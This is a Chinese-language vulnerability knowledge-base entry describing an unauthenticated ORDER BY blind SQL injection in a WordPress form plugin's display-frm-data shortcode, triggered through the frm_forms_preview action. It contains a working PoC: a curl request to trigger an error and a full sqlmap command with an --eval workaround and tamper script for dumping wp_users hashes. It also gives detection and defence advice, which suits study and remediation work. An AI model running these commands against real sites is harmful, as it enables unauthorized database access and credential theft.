---
id: web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind
title: 某 WordPress 表单插件 display-frm-data 短代码 order 属性 ORDER BY 盲注（未授权预览触发）：逗号被追加 it.id 干扰，sqlmap --eval 补 -it.id 并配 commalesslimit tamper
type: scenario
domain: web
path: web/generic/sqli
technique: display-frm-data-order-attribute-orderby-blind-sqli
tags:
- web
- sqli
- wordpress
- plugin
- shortcode
- order-by
- blind-sqli
- sqlmap
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: 2.05.02/2.05.03 修复（原文标记，未给受影响区间）
verification:
  verified_by: verifier-V1498
  verified_at: '2026-12-22T01:43:00+08:00'
  notes: 已对照译文核对：display-frm-data 的 order 属性进 ORDER BY、order=zzz 报错、order 含逗号时插件追加 it.id、sqlmap --eval 抵消与 commalesslimit tamper、--string 区分真假响应、目标 wp_users 数据，均与原文一致；修正错字「wo 有」为「要有」。affected_versions 按原文修复版本标记设置（2.05.02/2.05.03，未给受影响区间）。dedup 仅自身命中，其余 related（泛化 ORDER BY 与其它 WP 插件排序注入），非同链。未复现 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind/
draft: false
kb_aliases:
- display-frm-data order 注入
- WordPress 短代码 ORDER BY 盲注
- order_by order 短代码 SQL注入
- sqlmap eval 逗号 修补 it.id
---

## 一句话结论

某 WordPress 表单插件的 `[display-frm-data]` 短代码把 `order` 属性直接拼进 SQL 的 ORDER BY（列由 `order_by` 指定）：把该短代码塞进未授权的 `frm_forms_preview` 预览请求即可触发未登录 SQL 盲注，`order=zzz` 先打 SQL 报错确认；由于插件会往逗号分隔的每列后追加 `it.id`，用 sqlmap `--eval` 把 `,` 替换为 `,-it.id%2b` 抵消，再配 `commalesslimit` tamper 处理 LIMIT，即可爆库取 wp_users 哈希等数据。

## 原理

- **注入点**：`[display-frm-data id=123 order_by=id limit=1 order=zzz]` 的 `order` 属性被用于 `ORDER BY` 语句（`order_by` 选列、`order` 拼方向/表达式）。传 `order=zzz` 直接出 SQL 错误，说明未做白名单。
- **未授权可达**：短代码经 `action=frm_forms_preview` 的 `after_html`/`before_html` 在未登录请求中被评估（见 [[web-generic-auth-wordpress-form-plugin-unauth-preview-shortcode-eval]]）。
- **盲注**：SQL 结果不直接回显，只影响返回记录的顺序 → 布尔/时间盲注；sqlmap 足以拖库（WP 用户与密码哈希、插件表单数据、站点其它表）。
- **`order` 特殊处理**：当 `order` 值里有 `,`，插件会在每个排序项后追加 `it.id`（如注入 `SELECT a,b` 会变成 `SELECT a,it.id b`）。原文用 sqlmap 的 `--eval` 在每次替换前把 `,` 换成 `,-it.id%2b`，并在 `order_by` 里拼 `id,` 等，让追加的 `it.id` 抵消掉，恢复注入语义。
- **LIMIT 干扰**：用 `commalesslimit` tamper 模块避免 LIMIT 语句里的逗号问题。

## 触发条件

- 站点启用该表单插件（原文修复于 2.05.02/2.05.03），存在至少一个有效 form id（`id=123` 需替换）。
- 未授权预览可用（frm_forms_preview）。
- MySQL；要有可区分的真/假响应（原文 `--string test_string` 用表单里的已知字符串）。

## 利用步骤

1. 确认 form 预览可用并找到有效 form id。
2. 打报错：`after_html=[display-frm-data id=123 order_by=id limit=1 order=zzz]`。
3. 用 sqlmap 自动利用：`-p true --dbms mysql --technique B --string <form中已知字符串>`，`--eval` 修逗号追加 `it.id` 的问题，`--tamper commalesslimit`，`-D <database> --sql-query "SELECT user_name FROM wp_users WHERE id=1"`。
4. 枚举库表，取 wp_users 用户与密码哈希、该插件表单数据等。

## PoC

```bash
# 1) 报错确认
curl -s -i 'https://target.site/wp-admin/admin-ajax.php' \
    --data 'action=frm_forms_preview&after_html=[display-frm-data id=123 order_by=id limit=1 order=zzz]'

# 2) sqlmap 盲注（原文命令，database_name/123/test_string 按目标替换）
./sqlmap.py -u 'https://target.site/wp-admin/admin-ajax.php' \
    --data 'action=frm_forms_preview&before_html=[display-frm-data id=123 order_by=id limit=1 order="%2a( true=true )"]' \
    --param-del ' ' -p true --dbms mysql --technique B --string test_string \
    --eval 'true=true.replace(",",",-it.id%2b");order_by="id,"*true.count(",")+"id"' \
    --test-filter DUAL --tamper commalesslimit -D database_name \
    --sql-query "SELECT user_name FROM wp_users WHERE id=1"
```

## 变体与关联

- 通用 ORDER BY 标识符/表达式注入语境（esc_sql 拦不住无需引号的排序位置）见 [[web-generic-sqli-order-by-escsql-identifier-context-mismatch]]；其它 WP 插件排序注入对照 [[web-generic-sqli-wordpress-form-maker-asc-or-desc-orderby-time-blind]]、[[web-generic-sqli-wordpress-ultimate-member-sorting-cve-2024-1071]]。
- 触发入口（未授权预览简码）见 [[web-generic-auth-wordpress-form-plugin-unauth-preview-shortcode-eval]]。
- 拖库后的接管路径：SQLi 读同步插件缓存密钥 → 签名调 API 加管理员，见 [[web-generic-auth-wordpress-sync-plugin-cache-key-sqli-signed-manage-users-admin]]。

## 检测与防御

- 检测：未登录 POST admin-ajax.php 的 action=frm_forms_preview，after_html/before_html 内出现 display-frm-data 且 order/order_by 带非列名内容；SQL 错误日志出现 order by 片段（zzz、括号、逗号等）；预览接口异常高频。
- 防御：`order`/`order_by` 白名单（列名与 ASC/DESC 枚举，禁止任意表达式）；预览 action 加 nonce/权限；升级插件（2.05.02/2.05.03+）。
